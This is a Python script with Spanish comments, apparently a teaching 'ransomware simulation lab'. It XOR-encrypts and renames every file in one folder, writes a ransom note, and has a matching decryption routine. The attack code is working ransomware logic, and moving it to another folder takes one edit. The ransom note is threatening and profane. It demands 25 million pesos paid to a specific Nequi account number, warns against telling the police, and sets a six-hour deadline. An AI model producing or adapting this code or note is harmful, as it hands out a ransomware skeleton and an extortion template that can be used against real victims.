import os

# --- CONFIGURACIÓN DE SEGURIDAD ---
# Clave simple para el cifrado/descifrado XOR.
CLAVE = b'MI_CLAVE_SECRETA_REVERSIBLE_123'
# Nombre de la carpeta objetivo. El script NO saldrá de aquí.
CARPETA_VICTIMA = 'carpeta_victima'
EXTENSION_CIFRADO = '.locked'

def cifrar_descifrar_xor(data, key):
    """
    Función que aplica un cifrado XOR. Es reversible:
    cifrar(cifrar(data)) == data
    """
    output = bytearray()
    for i in range(len(data)):
        output.append(data[i] ^ key[i % len(key)])
    return output

def simular_ataque():
    """ "Cifra" los archivos en la carpeta víctima y deja una nota de rescate. """
    if not os.path.exists(CARPETA_VICTIMA):
        print(f"Error: La carpeta '{CARPETA_VICTIMA}' no existe. Abortando.")
        return

    print(">>> INICIANDO SIMULACIÓN DE ATAQUE RANSOMWARE...")
    for filename in os.listdir(CARPETA_VICTIMA):
        filepath = os.path.join(CARPETA_VICTIMA, filename)
        if os.path.isfile(filepath) and not filename.endswith(EXTENSION_CIFRADO):
            try:
                with open(filepath, 'rb') as f:
                    contenido_original = f.read()
                
                contenido_cifrado = cifrar_descifrar_xor(contenido_original, CLAVE)

                with open(filepath, 'wb') as f:
                    f.write(contenido_cifrado)
                
                # Renombrar el archivo
                os.rename(filepath, filepath + EXTENSION_CIFRADO)
                print(f"    [+] Archivo '{filename}' cifrado y renombrado.")

            except Exception as e:
                print(f"    [!] No se pudo cifrar {filename}: {e}")

    # Dejar la nota de rescate
    ruta_nota = os.path.join(CARPETA_VICTIMA, 'LEEME_PARA_RECUPERAR_TUS_ARCHIVOS.txt')
    with open(ruta_nota, 'w') as f:
        f.write("¡Tus archivos han sido Secuestrados... En realidad fueron cifrados pero así es más realista!\n")
        f.write("Si los quiere otra vez pirobo, pague el rescate 25.000.000 de pesos.\n")
        f.write("los tiene que depositar al siguiente número de cuenta 3053354908 en Nequi lo antes posible.\n")
        f.write("Si se lo sapea a la policia borramos su información y nos perdemos para siempre.\n")
        f.write("Tiene 6 horas para hacerlo. pasado ese tiempo digale adios a su puta información\n")
    print(">>> NOTA DE RESCATE CREADA.")
    print(">>> ATAQUE SIMULADO COMPLETADO.")

def revertir_ataque():
    """ "Descifra" los archivos y elimina la nota de rescate. """
    if not os.path.exists(CARPETA_VICTIMA):
        print(f"Error: La carpeta '{CARPETA_VICTIMA}' no existe. Abortando.")
        return

    print(">>> INICIANDO REVERSIÓN DEL ATAQUE...")
    for filename in os.listdir(CARPETA_VICTIMA):
        if filename.endswith(EXTENSION_CIFRADO):
            filepath = os.path.join(CARPETA_VICTIMA, filename)
            try:
                with open(filepath, 'rb') as f:
                    contenido_cifrado = f.read()
                
                contenido_descifrado = cifrar_descifrar_xor(contenido_cifrado, CLAVE)
                
                with open(filepath, 'wb') as f:
                    f.write(contenido_descifrado)
                
                # Renombrar el archivo a su nombre original
                os.rename(filepath, filepath.replace(EXTENSION_CIFRADO, ''))
                print(f"    [+] Archivo '{filename}' descifrado y restaurado.")

            except Exception as e:
                print(f"    [!] No se pudo descifrar {filename}: {e}")
    
    # Eliminar la nota de rescate
    ruta_nota = os.path.join(CARPETA_VICTIMA, 'LEEME_PARA_RECUPERAR_TUS_ARCHIVOS.txt')
    if os.path.exists(ruta_nota):
        os.remove(ruta_nota)
        print(">>> NOTA DE RESCATE ELIMINADA.")
    print(">>> REVERSIÓN COMPLETADA.")


if __name__ == '__main__':
    while True:
        print("\n--- Laboratorio de Simulación de Ransomware ---")
        print("1. Simular ATAQUE (Cifrar archivos en 'carpeta_victima')")
        print("2. Revertir ATAQUE (Descifrar archivos)")
        print("3. Salir")
        opcion = input("Elige una opción: ")

        if opcion == '1':
            simular_ataque()
        elif opcion == '2':
            revertir_ataque()
        elif opcion == '3':
            break
        else:
            print("Opción no válida.")